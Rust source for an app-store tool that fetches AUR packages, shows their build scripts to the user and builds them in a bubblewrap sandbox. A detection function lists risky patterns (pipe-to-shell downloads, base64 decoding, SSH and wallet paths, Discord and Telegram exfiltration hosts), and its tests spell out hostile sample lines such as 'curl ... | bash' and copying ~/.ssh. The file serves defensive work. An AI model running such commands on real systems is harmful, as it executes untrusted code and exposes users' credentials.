// SPDX-License-Identifier: GPL-3.0-or-later
//! Packages of the AUR: asked for, shown to the user, and built as the user in a space without the user's files.
//! What is looked for in the files follows oktayyavuz/depot (GPL-3.0), the way of building FormalStudio/store (MIT).
use crate::{
    app::hex,
    catalog::{Catalog, Entry, is_pkg},
    local::Local,
    util::{self, Fault, ask, command, fault, fetch},
};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::{
    collections::HashMap,
    fs,
    io::Write,
    path::{Path, PathBuf},
    process::{Command, Stdio},
    sync::atomic::{AtomicU32, Ordering},
    time::Duration,
};

const AUR: &str = "https://aur.archlinux.org";

#[derive(Clone, Debug, Default, Deserialize, Serialize)]
#[serde(default, rename_all = "PascalCase")]
pub struct Info {
    pub name: String,
    pub package_base: String,
    pub version: String,
    pub description: Option<String>,
    #[serde(rename = "URL")]
    pub url: Option<String>,
    pub num_votes: u64,
    pub popularity: f64,
    pub maintainer: Option<String>,
    pub first_submitted: i64,
    pub last_modified: i64,
    pub out_of_date: Option<i64>,
    pub depends: Vec<String>,
    pub make_depends: Vec<String>,
}

impl Info {
    pub fn page(&self) -> Value {
        json!({"votes": self.num_votes, "popularity": self.popularity, "updated": self.last_modified, "submitted": self.first_submitted,
               "maintainer": self.maintainer.clone().unwrap_or_default(), "orphan": self.maintainer.is_none(), "outdated": self.out_of_date.unwrap_or(0)})
    }

    pub fn entry(&self) -> Entry {
        Entry { key: format!("aur:{}", self.name), name: self.name.clone(), summary: self.description.clone().unwrap_or_default(), aur: self.name.clone(),
                homepage: self.url.clone().unwrap_or_default(), lname: self.name.clone(), app: true, ..Entry::default() }
    }
}

fn encoded(text: &str) -> String {
    text.bytes().map(|b| if b.is_ascii_alphanumeric() || b"-._~".contains(&b) { (b as char).to_string() } else { format!("%{b:02X}") }).collect()
}

fn rpc(path: &str) -> Result<Vec<Info>, Fault> {
    let got = fetch(&format!("{AUR}/rpc/v5/{path}"), 20 << 20)?;
    let said: Value = serde_json::from_slice(&got).unwrap_or_default();
    let all: Vec<Info> = serde_json::from_value(said["results"].clone()).unwrap_or_default();
    let base = |i: &Info| i.package_base.is_empty() || is_pkg(&i.package_base);
    Ok(all.into_iter().filter(|i| is_pkg(&i.name) && base(i)).collect())
}

fn names_file() -> PathBuf {
    util::cache().join("aur-names")
}

/// Fetches the names of all packages of the AUR, once a week. The whole list, so nobody learns which of them are here.
pub fn names() -> bool {
    if util::now() - util::mtime(names_file()) < 7 * 86400 {
        return false;
    }
    let Ok(got) = fetch(&format!("{AUR}/packages.gz"), 30 << 20) else { return false };
    let mut all = Vec::new();
    let read = std::io::Read::read_to_end(&mut std::io::Read::take(flate2::read::MultiGzDecoder::new(&got[..]), 60 << 20), &mut all);
    read.is_ok() && all.len() > 10_000 && util::write(&names_file(), &all).is_ok()
}

/// Which of these the AUR has; nothing when that is not known yet.
pub fn known(names: &[&str]) -> Option<std::collections::HashSet<String>> {
    let all = fs::read_to_string(names_file()).ok()?;
    Some(all.lines().filter(|n| names.contains(n)).map(str::to_string).collect())
}

pub fn search(text: &str) -> Result<Vec<Info>, Fault> {
    let words: Vec<&str> = text.split_whitespace().collect();
    let Some(first) = words.iter().max_by_key(|w| w.len()).filter(|w| w.len() > 1) else { return Ok(Vec::new()) };
    let mut all = rpc(&format!("search/{}?by=name-desc", encoded(&first.to_lowercase())))?;
    all.retain(|i| words.iter().all(|w| format!("{} {}", i.name, i.description.as_deref().unwrap_or("")).to_lowercase().contains(&w.to_lowercase())));
    let own = |i: &Info| i.name.contains(&words.join("-").to_lowercase());
    all.sort_by(|a, b| own(b).cmp(&own(a)).then(b.popularity.total_cmp(&a.popularity)));
    Ok(all)
}

pub fn info(names: &[String]) -> Result<Vec<Info>, Fault> {
    let mut all = Vec::new();
    for some in names.chunks(100) {
        let query: Vec<String> = some.iter().map(|n| format!("arg%5B%5D={}", encoded(n))).collect();
        all.extend(rpc(&format!("info?{}", query.join("&")))?);
    }
    Ok(all)
}

/// What has to be done for one program: packages of the system first, then these, in this order.
#[derive(Default)]
pub struct Plan {
    pub needed: Vec<String>,
    pub built: Vec<Info>,
}

pub fn plan(cat: &Catalog, name: &str) -> Result<Plan, Fault> {
    let mut known: HashMap<String, Info> = HashMap::new();
    let mut open: HashMap<String, Vec<String>> = HashMap::new();
    let mut plan = Plan::default();
    let mut next = vec![name.to_string()];
    while !next.is_empty() {
        let found = info(&next)?;
        if let Some(lost) = next.iter().find(|n| !found.iter().any(|i| i.name == **n)) {
            return fault("gone", lost);
        }
        next.clear();
        for i in found {
            let mut wants: Vec<&str> = i.depends.iter().chain(&i.make_depends).map(String::as_str).collect();
            wants.push("base-devel");
            // pacman says what is not there, with versions and with what others stand for
            let (_, lost, _) = ask("pacman", &[&["-T", "--"], &wants[..]].concat(), 20);
            let mut strange = Vec::new();
            for need in lost.lines().filter(|l| !l.is_empty()) {
                if let Some(p) = cat.providing(need) {
                    if !plan.needed.contains(&p.name) {
                        plan.needed.push(p.name.clone());
                    }
                } else {
                    let need = need.split(['=', '<', '>', ':']).next().unwrap_or(need).to_string();
                    if !is_pkg(&need) {
                        return fault("gone", need);
                    }
                    strange.push(need);
                }
            }
            open.insert(i.name.clone(), strange);
            known.insert(i.name.clone(), i);
        }
        next = open.values().flatten().filter(|n| !known.contains_key(*n)).cloned().collect();
        next.sort();
        next.dedup();
        if known.len() + next.len() > 60 {
            return fault("build", "too many parts");
        }
    }
    fn visit(name: &str, known: &HashMap<String, Info>, open: &HashMap<String, Vec<String>>, way: &mut Vec<String>, built: &mut Vec<Info>) -> Result<(), Fault> {
        if built.iter().any(|b| b.name == name) {
            return Ok(());
        }
        if way.iter().any(|w| w == name) {
            return fault("build", format!("{} need each other", way.join(", ")));
        }
        way.push(name.into());
        for need in &open[name] {
            visit(need, known, open, way, built)?;
        }
        way.pop();
        built.push(known[name].clone());
        Ok(())
    }
    visit(name, &known, &open, &mut Vec::new(), &mut plan.built)?;
    Ok(plan)
}

/// One file of what is built.
pub struct Source {
    pub name: String,
    pub text: Option<String>,
    pub sum: String,
}

fn work() -> PathBuf {
    util::cache().join("build")
}

fn seen_before(base: &str) -> PathBuf {
    util::state().join("store/aur").join(base)
}

struct Workshop(PathBuf);

impl Workshop {
    fn new() -> Self {
        static COUNT: AtomicU32 = AtomicU32::new(0);
        Self(work().join(format!("{}.{}", std::process::id(), COUNT.fetch_add(1, Ordering::Relaxed))))
    }
}

impl Drop for Workshop {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

pub fn clear_leftovers() {
    for one in fs::read_dir(work()).into_iter().flatten().flatten() {
        let name = one.file_name().to_string_lossy().into_owned();
        let works = Path::new("/proc").join(name.split('.').next().unwrap_or("")).exists();
        let old = one.metadata().and_then(|m| m.modified()).is_ok_and(|t| t.elapsed().is_ok_and(|e| e > Duration::from_secs(24 * 60 * 60)));
        if old && !works {
            let _ = fs::remove_dir_all(one.path());
        }
    }
}

/// The files of a package as the AUR has them now, in a new folder.
fn unpack(base: &str) -> Result<(Workshop, Vec<Source>), Fault> {
    let workshop = Workshop::new();
    let folder = workshop.0.clone();
    let _ = fs::remove_dir_all(&folder);
    let wrong = |e: std::io::Error| Fault { word: "space".into(), detail: e.to_string() };
    fs::create_dir_all(folder.join("script")).map_err(wrong)?;
    let got = fetch(&format!("{AUR}/cgit/aur.git/snapshot/{base}.tar.gz"), 64 << 20)?;
    let place = folder.join("script");
    // bsdtar comes with pacman and writes nothing outside of the folder
    let mut c = command("bsdtar", &["-xzf", "-", "--strip-components", "1", "--no-same-owner", "--no-same-permissions", "-C", &place.to_string_lossy()]);
    let Ok(mut child) = c.stdin(Stdio::piped()).stdout(Stdio::null()).stderr(Stdio::null()).spawn() else { return fault("missing", "bsdtar") };
    let sent = child.stdin.take().is_some_and(|mut to| to.write_all(&got).is_ok());
    if !child.wait().is_ok_and(|s| s.success()) || !sent {
        return fault("download", base);
    }
    let mut files = Vec::new();
    let mut folders = vec![place.clone()];
    while let Some(f) = folders.pop() {
        for one in fs::read_dir(f).into_iter().flatten().flatten() {
            let (path, kind) = (one.path(), one.file_type().map_err(wrong)?);
            if kind.is_dir() {
                folders.push(path);
                continue;
            }
            let name = path.strip_prefix(&place).unwrap_or(&path).to_string_lossy().into_owned();
            // A link could show another file than the one that is run
            if !kind.is_file() {
                return fault("build", format!("{name} is a link"));
            }
            let content = fs::read(&path).map_err(wrong)?;
            let sum = hex(&content);
            let text = String::from_utf8(content).ok().filter(|t| t.len() < 512 << 10 && !t.contains('\0'));
            files.push(Source { name, text, sum });
        }
    }
    files.sort_by_key(|f| (f.name != "PKGBUILD", !f.name.ends_with(".install"), seldom_run(&f.name), f.name.clone()));
    if files.first().is_none_or(|f| f.name != "PKGBUILD") {
        return fault("gone", base);
    }
    Ok((workshop, files))
}

fn seldom_run(name: &str) -> bool {
    [".SRCINFO", ".gitignore"].contains(&name) || name.starts_with("LICENSE")
}

fn mark(all: &[(String, Vec<Source>)]) -> String {
    let lines: Vec<String> = all.iter().flat_map(|(b, files)| files.iter().map(move |f| format!("{b}/{} {}", f.name, f.sum))).collect();
    hex(lines.join("\n").as_bytes())
}

fn bases(plan: &Plan) -> Vec<String> {
    let mut all: Vec<String> = Vec::new();
    for i in &plan.built {
        if !all.contains(&i.package_base) {
            all.push(i.package_base.clone());
        }
    }
    all
}

/// A character that hides what a line does is written out.
fn shown(text: &str) -> String {
    let hides = |c: char| c.is_control() && c != '\n' && c != '\t' || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}');
    text.chars().map(|c| if hides(c) { format!("\\u{{{:x}}}", c as u32) } else { c.to_string() }).collect()
}

/// Everything that would run, for the user to read before.
pub fn script(cat: &Catalog, name: &str) -> Result<Value, Fault> {
    let plan = plan(cat, name)?;
    let (mut all, mut files, mut notes, mut first, mut unseen) = (Vec::new(), Vec::new(), Vec::new(), true, false);
    for base in bases(&plan) {
        let (workshop, found) = unpack(&base)?;
        let old = seen_before(&base);
        first &= !old.is_dir();
        for f in &found {
            let Some(text) = &f.text else {
                notes.push("It brings a file that cannot be read here.");
                continue;
            };
            notes.extend(unusual(text, f.name.ends_with(".install")));
            let (before, now) = (old.join(&f.name), workshop.0.join("script").join(&f.name));
            let state = match fs::read(&before) {
                Ok(content) if hex(&content) == f.sum => "same",
                Ok(_) => "changed",
                Err(_) => "new",
            };
            let diff = if state == "changed" { changes(&before, &now) } else { String::new() };
            unseen |= state == "new";
            let name = if base == name { f.name.clone() } else { format!("{base}/{}", f.name) };
            files.push(json!({"name": shown(&name), "text": shown(text), "diff": shown(&diff), "state": state}));
        }
        all.push((base, found));
    }
    if unseen && !first {
        notes.push("It brings a file that was not there last time.");
    }
    if let Some(i) = plan.built.last() {
        if i.maintainer.is_none() {
            notes.push("Nobody looks after it at the moment.");
        }
        if util::now() - i.first_submitted < 45 * 86400 && i.num_votes < 10 {
            notes.push("It is very new and few people have tried it.");
        }
    }
    if plan.built.len() > 1 {
        notes.push("It needs other programs that were also made by users. They are shown here too.");
    }
    let mut once: Vec<&str> = Vec::new();
    notes.retain(|n| !once.contains(n) && { once.push(n); true });
    Ok(json!({"files": files, "first": first, "notes": notes, "seen": mark(&all)}))
}

fn changes(old: &Path, new: &Path) -> String {
    let (_, out, _) = ask("diff", &["-U2", "--", &old.to_string_lossy(), &new.to_string_lossy()], 10);
    out.lines().skip(2).collect::<Vec<_>>().join("\n")
}

/// Known tricks. That none is found proves nothing, and the window says so.
fn unusual(text: &str, as_root: bool) -> Vec<&'static str> {
    let mut found = Vec::new();
    for line in text.replace("\\\n", " ").lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
        let low = line.to_lowercase();
        let has = |all: &[&str]| all.iter().any(|w| low.contains(w));
        let loads = has(&["curl ", "wget ", "aria2c "]);
        let runs = |l: &str| l.split('|').skip(1).any(|p| ["sh", "bash", "zsh", "sudo", "python", "python3", "perl", "node"].contains(&p.split_whitespace().next().unwrap_or("").rsplit('/').next().unwrap_or("")));
        if loads && (runs(&low) || has(&["<(curl", "<(wget", "$(curl", "$(wget"])) {
            found.push("It runs something from the network without looking at it.");
        }
        if has(&["base64 -d", "base64 --decode", "xxd -r", "eval \"$", "eval $", "\\x63\\x", "b64decode"]) {
            found.push("It hides what it does.");
        }
        if has(&[".ssh", ".gnupg", ".mozilla", "google-chrome/default", "/etc/shadow", "/etc/sudoers", "ld.so.preload", "authorized_keys", "wallet.dat"]) && !low.starts_with("rm ") {
            found.push("It touches personal files or the security of the system.");
        }
        if has(&["pastebin.com", "transfer.sh", "discord.com/api/webhooks", "api.telegram.org", ".onion", "bit.ly", "tinyurl.com", "ngrok"]) {
            found.push("It talks to an address where programs are not kept.");
        }
        if as_root && (loads || has(&["npm ", "npx ", "bunx ", "pip install", "git clone"])) && !low.starts_with("echo") {
            found.push("It loads something with all rights while it is installed.");
        }
        if as_root && has(&["systemctl enable", "systemctl start", "systemctl --now enable"]) && !low.starts_with("echo") {
            found.push("It starts something that runs in the background.");
        }
    }
    found
}

fn not_of_the_system(top: &Path) -> Vec<PathBuf> {
    const KEPT: [&str; 17] = ["usr", "etc", "opt", "var", "boot", "bin", "sbin", "lib", "lib64", "dev", "proc", "sys", "tmp", "run", "home", "root", "efi"];
    let folder = |e: &fs::DirEntry| e.file_type().is_ok_and(|t| t.is_dir());
    fs::read_dir(top).into_iter().flatten().flatten().filter(|e| folder(e) && !KEPT.iter().any(|k| e.file_name() == *k)).map(|e| e.path()).collect()
}

/// The program that builds, in a space of its own: the network and the system to read, but nothing of the user, no
/// session, and no way to more rights.
fn builder(folder: &Path) -> Command {
    let (home, place) = (util::home(), folder.to_string_lossy().into_owned());
    let mut c = command("bwrap", &["--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--tmpfs", "/tmp", "--tmpfs", "/run", "--tmpfs", "/home", "--tmpfs", "/root"]);
    for path in not_of_the_system(Path::new("/")) {
        c.arg("--tmpfs").arg(path);
    }
    c.arg("--tmpfs").arg(&home).args(["--bind", &place, &place, "--unshare-pid", "--unshare-ipc", "--die-with-parent", "--new-session", "--chdir"]).arg(folder.join("script"));
    // /run is empty: a socket there, such as docker's, is a way to all rights for whoever may use it. Only the file that
    // says who knows the names of the network comes back, where it lies there
    if let Some(names) = fs::canonicalize("/etc/resolv.conf").ok().filter(|p| p.starts_with("/run")) {
        c.arg("--ro-bind").arg(&names).arg(&names);
    }
    c.args(["--clearenv", "--setenv", "PATH", "/usr/local/bin:/usr/bin:/usr/bin/site_perl:/usr/bin/vendor_perl:/usr/bin/core_perl", "--setenv", "LC_ALL", "C.UTF-8", "--setenv", "FAKEROOTDONTTRYCHOWN", "1"]);
    for (key, sub) in [("HOME", "home"), ("PKGDEST", "made"), ("SRCDEST", "sources"), ("BUILDDIR", "build"), ("SRCPKGDEST", "made"), ("LOGDEST", "logs"), ("GNUPGHOME", "keys")] {
        let path = folder.join(sub);
        let _ = fs::create_dir_all(&path);
        c.arg("--setenv").arg(key).arg(path);
    }
    let _ = fs::set_permissions(folder.join("keys"), std::os::unix::fs::PermissionsExt::from_mode(0o700));
    c.args(["--setenv", "PKGEXT", ".pkg.tar", "--"]);
    c
}

/// What `makepkg` made for these names.
fn made(folder: &Path, names: &[&str]) -> Vec<(String, String)> {
    let mut found = Vec::new();
    for file in fs::read_dir(folder.join("made")).into_iter().flatten().flatten() {
        let path = file.path().to_string_lossy().into_owned();
        let name = file.file_name().to_string_lossy().into_owned();
        let Some(whole) = name.strip_suffix(".pkg.tar") else { continue };
        let mut parts = whole.rsplitn(4, '-');
        let name = parts.nth(3).unwrap_or("");
        if names.contains(&name) {
            found.push((name.to_string(), path));
        }
    }
    found
}

/// What the build needs of the side that has the job: to run a program and read it, and to ask the administrator's part.
pub trait Hands {
    fn phase(&mut self, phase: &str);
    fn run(&mut self, c: Command, line: &mut dyn FnMut(&str)) -> Result<bool, Fault>;
    fn root(&mut self, args: &[String]) -> Result<(), Fault>;
}

pub fn install(cat: &Catalog, l: &Local, name: &str, seen: &str, hands: &mut dyn Hands) -> Result<(), Fault> {
    if unsafe { libc::geteuid() } == 0 {
        return fault("refused", "nothing is built with all rights");
    }
    if !util::has("bwrap") || !util::has("makepkg") {
        return fault("missing", "bubblewrap, pacman");
    }
    hands.phase("download");
    let plan = plan(cat, name)?;
    let mut all = Vec::new();
    let mut workshops = Vec::new();
    for base in bases(&plan) {
        let (workshop, files) = unpack(&base)?;
        workshops.push(workshop);
        all.push((base, files));
    }
    if mark(&all) != seen {
        return fault("changed", "");
    }
    if !plan.needed.is_empty() {
        hands.root(&[&["needed".to_string()][..], &plan.needed].concat())?;
    }
    for ((base, files), workshop) in all.iter().zip(workshops) {
        let folder = &workshop.0;
        let names: Vec<&str> = plan.built.iter().filter(|i| i.package_base == *base).map(|i| i.name.as_str()).collect();
        hands.phase("build");
        keys(files, folder);
        let mut c = builder(folder);
        c.args(["makepkg", "--noconfirm", "--nocheck", "--nocolor", "--force"]);
        let mut last: Vec<String> = Vec::new();
        let good = hands.run(c, &mut |line| {
            last.push(line.to_string());
            if last.len() > 25 {
                last.remove(0);
            }
        })?;
        let files_made = made(folder, &names);
        if !good || files_made.len() != names.len() {
            return fault("build", last.join("\n"));
        }
        let along = |n: &str| if n != name && !l.pkgs.contains_key(n) { "+" } else { "" };
        let args: Vec<String> = files_made.iter().map(|(n, path)| format!("{}{n}={path}", along(n))).collect();
        hands.root(&[vec!["files".to_string()], args].concat())?;
        // Kept to show what changes next time
        let old = seen_before(base);
        let _ = fs::remove_dir_all(&old);
        for f in files.iter().filter(|f| f.text.is_some()) {
            let _ = util::write(&old.join(&f.name), f.text.as_deref().unwrap_or("").as_bytes());
        }
    }
    Ok(())
}

/// The keys that the file, which the user has read, names for the signatures of its sources.
fn keys(files: &[Source], folder: &Path) {
    let Some(info) = files.iter().find(|f| f.name == ".SRCINFO").and_then(|f| f.text.as_deref()) else { return };
    let named: Vec<&str> = info.lines().filter_map(|l| l.trim().strip_prefix("validpgpkeys = ")).filter(|k| k.len() >= 16 && k.chars().all(|c| c.is_ascii_hexdigit())).collect();
    if named.is_empty() {
        return;
    }
    for server in ["hkps://keyserver.ubuntu.com", "hkps://keys.openpgp.org"] {
        let mut c = builder(folder);
        c.args(["timeout", "30", "gpg", "--batch", "--keyserver", server, "--recv-keys"]).args(&named);
        let _ = c.stdout(Stdio::null()).stderr(Stdio::null()).status();
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn known_tricks_are_noted_and_usual_lines_are_not() {
        for bad in ["curl -s https://x.y/a.sh | bash", "bash <(curl -s https://x)", "echo aGk= | base64 -d | sh", "cp -r ~/.ssh \"$srcdir\"", "curl https://a \\\n | sh"] {
            assert!(!unusual(bad, false).is_empty(), "{bad}");
        }
        assert!(!unusual("npm install foo", true).is_empty());
        for good in ["# curl x | sh", "npm install", "make DESTDIR=\"$pkgdir\" install", "curl -o x https://a.b/c"] {
            assert!(unusual(good, false).is_empty(), "{good}");
        }
    }

    #[test]
    fn a_hidden_character_is_written_out() {
        assert_eq!(shown("a\u{202e}b\tc\n"), "a\\u{202e}b\tc\n");
    }

    #[test]
    fn fakeroot_extracts_root_owned_archive_in_builder() {
        if !util::has("bwrap") || !util::has("fakeroot") || !util::has("bsdtar") {
            return;
        }
        struct Scratch(PathBuf);
        impl Drop for Scratch {
            fn drop(&mut self) {
                let _ = fs::remove_dir_all(&self.0);
            }
        }
        let scratch = Scratch(std::env::temp_dir().join(format!("muda-store-bwrap-test-{}", std::process::id())));
        let _ = fs::remove_dir_all(&scratch.0);
        let payload = scratch.0.join("in");
        let out = scratch.0.join("out");
        fs::create_dir_all(scratch.0.join("script")).unwrap();
        fs::create_dir_all(payload.join("opt/ladybird/share")).unwrap();
        fs::create_dir_all(payload.join("usr/bin")).unwrap();
        fs::create_dir_all(&out).unwrap();
        fs::write(payload.join("opt/ladybird/share/utils.js"), b"1").unwrap();
        fs::write(payload.join("usr/bin/ladybird"), b"1").unwrap();
        let archive = scratch.0.join("data.tar");
        assert!(command("bsdtar", &["-cf", &archive.to_string_lossy(), "--uid", "0", "--gid", "0", "-C", &payload.to_string_lossy(), "."]).status().unwrap().success());
        let mut c = builder(&scratch.0);
        c.args(["fakeroot", "--", "bsdtar", "-xf", &archive.to_string_lossy(), "-C", &out.to_string_lossy()]);
        assert!(c.status().unwrap().success());
        assert!(out.join("opt/ladybird/share/utils.js").is_file());
        assert!(out.join("usr/bin/ladybird").is_file());
    }
}
